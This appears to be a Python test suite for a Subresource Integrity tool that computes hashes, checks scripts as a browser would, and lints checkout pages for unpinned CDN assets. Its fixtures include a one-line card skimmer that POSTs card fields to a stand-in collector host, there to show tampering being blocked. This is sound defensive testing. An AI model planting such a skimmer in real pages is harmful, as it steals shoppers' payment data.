import base64
import hashlib
import unittest

from solution import (Finding, browser_runs, lint_page, naive_browser_runs,
                      parse_integrity, sri_hash)

PAGE_URL = "https://shop.example/checkout"
CDN_URL = "https://cdn.example-static.net/payform/2.4.1/payform.min.js"
REVIEWED_SCRIPT = b"/* payform 2.4.1 */ function mountCardForm(el){ /* ... */ }"
SKIMMER = b";fetch('https://collector.invalid/c',{method:'POST',body:cardFields()});"
TAMPERED_SCRIPT = REVIEWED_SCRIPT + SKIMMER


def script_tag(extra: str = "") -> str:
    return f'<script src="{CDN_URL}"{extra}></script>'


def pinned_tag() -> str:
    return script_tag(f' integrity="{sri_hash(REVIEWED_SCRIPT)}" crossorigin="anonymous"')


class ReproduceProblem(unittest.TestCase):
    def test_browser_runs_the_tampered_script_from_the_original_tag(self):
        self.assertTrue(naive_browser_runs(TAMPERED_SCRIPT, None))

    def test_tampered_script_still_runs_when_the_integrity_attribute_is_missing(self):
        self.assertTrue(browser_runs(TAMPERED_SCRIPT, None))


class FixComputesSriHashes(unittest.TestCase):
    def test_hash_is_algorithm_dash_base64_of_the_digest(self):
        expected = base64.b64encode(hashlib.sha384(REVIEWED_SCRIPT).digest()).decode()
        self.assertEqual(sri_hash(REVIEWED_SCRIPT), f"sha384-{expected}")

    def test_sha384_digest_is_64_base64_characters(self):
        self.assertEqual(len(sri_hash(REVIEWED_SCRIPT).split("-", 1)[1]), 64)

    def test_sha256_and_sha512_are_supported(self):
        self.assertTrue(sri_hash(REVIEWED_SCRIPT, "sha256").startswith("sha256-"))
        self.assertTrue(sri_hash(REVIEWED_SCRIPT, "sha512").startswith("sha512-"))

    def test_md5_is_refused(self):
        with self.assertRaises(ValueError):
            sri_hash(REVIEWED_SCRIPT, "md5")


class FixBrowserCheck(unittest.TestCase):
    def test_reviewed_script_runs_when_its_hash_matches(self):
        self.assertTrue(browser_runs(REVIEWED_SCRIPT, sri_hash(REVIEWED_SCRIPT)))

    def test_tampered_script_is_blocked(self):
        self.assertFalse(browser_runs(TAMPERED_SCRIPT, sri_hash(REVIEWED_SCRIPT)))

    def test_any_listed_hash_of_the_strongest_algorithm_may_match(self):
        other_version = sri_hash(b"/* payform 2.4.2 */", "sha384")
        integrity = f"{other_version} {sri_hash(REVIEWED_SCRIPT)}"
        self.assertTrue(browser_runs(REVIEWED_SCRIPT, integrity))

    def test_weaker_matching_hash_does_not_override_a_stronger_mismatch(self):
        integrity = f"{sri_hash(TAMPERED_SCRIPT, 'sha256')} {sri_hash(REVIEWED_SCRIPT, 'sha512')}"
        self.assertFalse(browser_runs(TAMPERED_SCRIPT, integrity))

    def test_unknown_algorithms_are_ignored(self):
        md5 = base64.b64encode(hashlib.md5(TAMPERED_SCRIPT).digest()).decode()
        integrity = f"md5-{md5} {sri_hash(REVIEWED_SCRIPT)}"
        self.assertEqual(parse_integrity(integrity), parse_integrity(sri_hash(REVIEWED_SCRIPT)))
        self.assertFalse(browser_runs(TAMPERED_SCRIPT, integrity))

    def test_options_after_the_digest_are_ignored(self):
        self.assertTrue(browser_runs(REVIEWED_SCRIPT, sri_hash(REVIEWED_SCRIPT) + "?v=2"))


class FixPageLinter(unittest.TestCase):
    def test_incident_checkout_page_is_flagged_for_integrity_and_crossorigin(self):
        self.assertEqual(lint_page(script_tag(), PAGE_URL), [
            Finding("script", CDN_URL, "missing integrity (no sha256/384/512 hash)"),
            Finding("script", CDN_URL, "missing crossorigin"),
        ])

    def test_pinned_cdn_script_passes(self):
        self.assertEqual(lint_page(pinned_tag(), PAGE_URL), [])

    def test_integrity_without_crossorigin_is_flagged(self):
        html = script_tag(f' integrity="{sri_hash(REVIEWED_SCRIPT)}"')
        self.assertEqual([f.problem for f in lint_page(html, PAGE_URL)], ["missing crossorigin"])

    def test_integrity_with_only_an_unknown_algorithm_counts_as_missing(self):
        html = script_tag(' integrity="md5-abc" crossorigin="anonymous"')
        self.assertEqual([f.problem for f in lint_page(html, PAGE_URL)],
                         ["missing integrity (no sha256/384/512 hash)"])

    def test_protocol_relative_cdn_url_is_treated_as_cross_origin(self):
        html = '<script src="//cdn.example-static.net/lib.js"></script>'
        self.assertEqual(lint_page(html, PAGE_URL)[0].url, "https://cdn.example-static.net/lib.js")

    def test_cdn_stylesheet_without_integrity_is_flagged(self):
        html = '<link rel="stylesheet" href="https://cdn.example-static.net/payform.css">'
        self.assertEqual(len(lint_page(html, PAGE_URL)), 2)

    def test_same_origin_script_is_not_flagged(self):
        html = '<script src="/static/app.js"></script><script src="https://shop.example:443/a.js"></script>'
        self.assertEqual(lint_page(html, PAGE_URL), [])

    def test_inline_script_and_non_fetching_links_are_ignored(self):
        html = '<script>init()</script><link rel="canonical" href="https://other.example/x">'
        self.assertEqual(lint_page(html, PAGE_URL), [])

    def test_other_subdomain_is_cross_origin(self):
        html = '<script src="https://static.shop.example/app.js"></script>'
        self.assertEqual(len(lint_page(html, PAGE_URL)), 2)


if __name__ == "__main__":
    unittest.main()
